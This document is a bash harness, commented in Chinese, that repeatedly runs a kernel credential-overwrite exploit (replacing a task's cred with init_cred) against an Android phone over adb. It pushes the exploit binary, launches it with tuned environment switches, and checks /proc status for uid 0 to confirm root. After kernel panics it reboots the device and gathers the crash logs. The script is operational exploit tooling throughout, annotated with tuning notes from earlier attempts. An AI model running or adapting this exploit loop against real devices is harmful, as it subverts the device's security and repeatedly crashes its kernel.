#!/bin/bash
# A611: 常驻刷 credhack 样本（task->cred = init_cred）
#   判据：/proc/<pid>/status 的 Uid 出现 0 0 0 0（走 real_cred）或 ev 出现 47530000
cd "$(dirname "$0")/../.." || exit 1
MAX=${1:-200}; DEV=192.168.31.142:5555
MINUP=${MINUP:-70}   # ★A611b: 三星经验——开机 <120s 时写窗口关闭(ret=0)，必须等够 boot quiet window
BIN=tmp/root/bin/glf.p177; EXP=bc4a1b9f7c76e273ec3087e3ffec1d11
LOG=tmp/root/credhack_attempts.log
# ★A672: 不再继承 stage7.sh 的 ENVS（里面堆了大量互相冲突的历史开关：
#   LM_WAITER（已证堵死写路径）、GU_SAMPLE（定向采样失败）、NO_EXIT / PARK_FOREVER / PARK_SPIN / HOLD
#   （会抢在触发前自旋）、TRIG_N（另一条触发路径）、WTASK_ZERO、CRED/CRED_HEUR/CRED_NOTASK…）
#   改为只保留经本机验证过的最小集合。
# ★A672a 回退：最小环境会改变 W 线程栈布局 ⇒ 盖章几何失配（实测三连 stamp-loss）。
#   盖章几何与开关集强耦合，保留 stage7 的原始 ENVS，仅过滤已证有害的四个。
BASE="$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh | tr ' ' '\n' | grep -vE '^G12_(T2_DELAY|CREDHIJACK|OWNER_TASK|LM_WAITER)' | tr '\n' ' ')"
E="$BASE G12_T2_DELAY=0 G12_STAMP_REPEAT=8 G12_MC_IF=wlan0 G12_LZ_SEL=1 G12_WATCH_UID=1 G12_WATCH_SEL=1 G12_LM_FAKE2=1 G12_TREE_ROOT=1 G12_SAFE_DEFAULT=1 G12_MMAP_EV=1 G12_FV_LONG=1"
wait_dev() { local i U; for i in $(seq 1 60); do adb connect $DEV >/dev/null 2>&1
  U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt ${MINUP:-130} ] 2>/dev/null && { echo "up=$U"; return 0; }; sleep 15; done; return 1; }
for A in $(seq 1 $MAX); do
  echo "===== credhack $A $(date +%H:%M:%S) MINUP=$MINUP =====" >> $LOG
  wait_dev || { echo "device-down" >> $LOG; sleep 30; continue; }
  M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null"|cut -d' ' -f1|tr -d '\r')
  [ "$M" != "$EXP" ] && { timeout 90 adb -s $DEV push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
    M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null"|cut -d' ' -f1|tr -d '\r'); }
  echo "md5=$M" >> $LOG
  timeout 20 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null; rm -f /data/local/tmp/gl_ev.bin; : > /data/local/tmp/gl12.log' >/dev/null 2>&1
  IDX=0   # ★A699: 已用自旋线程让本进程 cred 成为多数票，固定取票王
  echo "cred-idx-rot=$IDX" >> $LOG
  timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E G12_CRED_IDX=$IDX nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1
  HIT=0
  for k in $(seq 1 12); do
    sleep 0.4
    P=$(timeout 6 adb -s $DEV shell 'pidof glfZ' 2>/dev/null|tr -d '\r'); [ -z "$P" ] && continue
    UU=$(timeout 6 adb -s $DEV shell "grep -E '^Uid' /proc/$P/status" 2>/dev/null|tr -d '\r')
    case "$UU" in *"0	0	0	0"*) echo "★★★ HIT $UU" | tee -a $LOG; HIT=1; break;; esac
  done
  echo "alive=$(timeout 6 adb -s $DEV shell 'pidof glfZ 2>/dev/null' 2>/dev/null|tr -d '\r')" >> $LOG   # glfZ-alive-check
  echo "ev=$(timeout 8 adb -s $DEV shell 'od -A n -t x4 /data/local/tmp/gl_ev.bin 2>/dev/null|head -2|tr -s " "' 2>/dev/null|tr -d '\r'|tr '\n' ' ')" >> $LOG
  # ★A643: 显式抓判据行（tail -3 会截掉 selfcomm/maincomm）

  # ★A646: 空 comm 也必须报（WRITE_VAL=0 落地后 comm 首字节归零 ⇒ 读出来是空）。
  # 用 cmdline 非空过滤掉"正在退出的进程"这类噪声。
  # ★A660: 二进制不能走 shell 变量（会被 adb/od/sh 处理坏）——直接按十六进制字节判
  # ★A661: 逐字节判非可打印（旧版只看首字节 ⇒ 指针字节首字节常是可打印的 0x60，永远漏判）
  BAD=$(timeout 35 adb -s $DEV shell 'for f in /proc/[0-9]*/comm /proc/[0-9]*/task/[0-9]*/comm; do [ -f "$f" ] || continue; for b in $(od -An -tx1 -N8 "$f" 2>/dev/null); do case "$b" in 0a) continue;; 0[0-9a-f]|1[0-9a-f]|7f|8[0-9a-f]|9[0-9a-f]|a[0-9a-f]|b[0-9a-f]|c[0-9a-f]|d[0-9a-f]|e[0-9a-f]|f[0-9a-f]) echo "NONPRINT $f byte=$b"; break;; esac; done; done' 2>/dev/null|tr -d '\r'|head -4)
  [ -n "$BAD" ] && echo "★★★ GARBAGE-COMM: $BAD" | tee -a $LOG
  [ "$HIT" = "1" ] && { timeout 20 adb -s $DEV shell 'cat /proc/$(pidof glfZ)/status 2>/dev/null|head -8' > tmp/root/HIT_credhack.txt 2>&1; exit 0; }
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
  # ★A623: 公开实现实测"连续 panic 后命中率显著下降(churn)"，一次开机只试一次；
  # 本轮结束后主动重启，拿一个干净 boot 再试。
  if ping -c1 -W2 192.168.31.142 >/dev/null 2>&1; then
    echo "reboot-for-clean-boot" >> $LOG
    timeout 20 adb -s $DEV reboot >/dev/null 2>&1
    sleep 20
  fi
  # ★A630: panic 后设备会短暂不可达 —— 必须先等它回来，否则 KP 拉不到（正是最关键的判据）
  for _w in $(seq 1 30); do adb connect $DEV >/dev/null 2>&1
    POK=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
    [ -n "$POK" ] && break; sleep 10; done
  # ★A654: mark() 是 fsync 落盘的，panic 后仍在 —— 必须在"等设备回来"之后再读，否则恒为空
  echo "mark=$(timeout 15 adb -s $DEV shell 'grep -aE "fakecredlow|selfcomm|maincomm|trig-verify|srr |SP fut=|ssm-join|mjoin|rampprobe|credtest|credtest2|lz-sel|x8stat|cred-idx|gu-ip|gu-cred|kaslr|lz-sel-kaslr|WATCH-SEL|WATCH-SEL|WATCH-UIDMAGIC|trig-ret|fv-done|w-uid|x8-early|WATCH-UID0|leafzero2|leafprobe|probe2 lz2-hb|fillprobe|uid-watch|leafzero|skip-no-cred|wcomm|w-leak|gtask-relink|gu-HIT|gu-keep|leak-start|x8-cred" /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')" >> $LOG
  N=$(timeout 12 adb -s $DEV shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1'|tr -d '\r')
  if [ -n "$N" ]; then
    KB=$(basename "$N")
    LAST=$(cat tmp/root/kp/.last_processed 2>/dev/null)
    if [ "$KB" != "$LAST" ]; then
      timeout 120 adb -s $DEV pull "$N" "tmp/root/kp/$KB" >/dev/null 2>&1
      if [ -s "tmp/root/kp/$KB" ]; then
        echo "$KB" > tmp/root/kp/.last_processed
        python3 tmp/root/kp_verdict.py "tmp/root/kp/$KB" "$KB" 2>/dev/null | tee -a $LOG

      fi
    else
      echo "kp=unchanged($KB)" >> $LOG
    fi
  fi
done
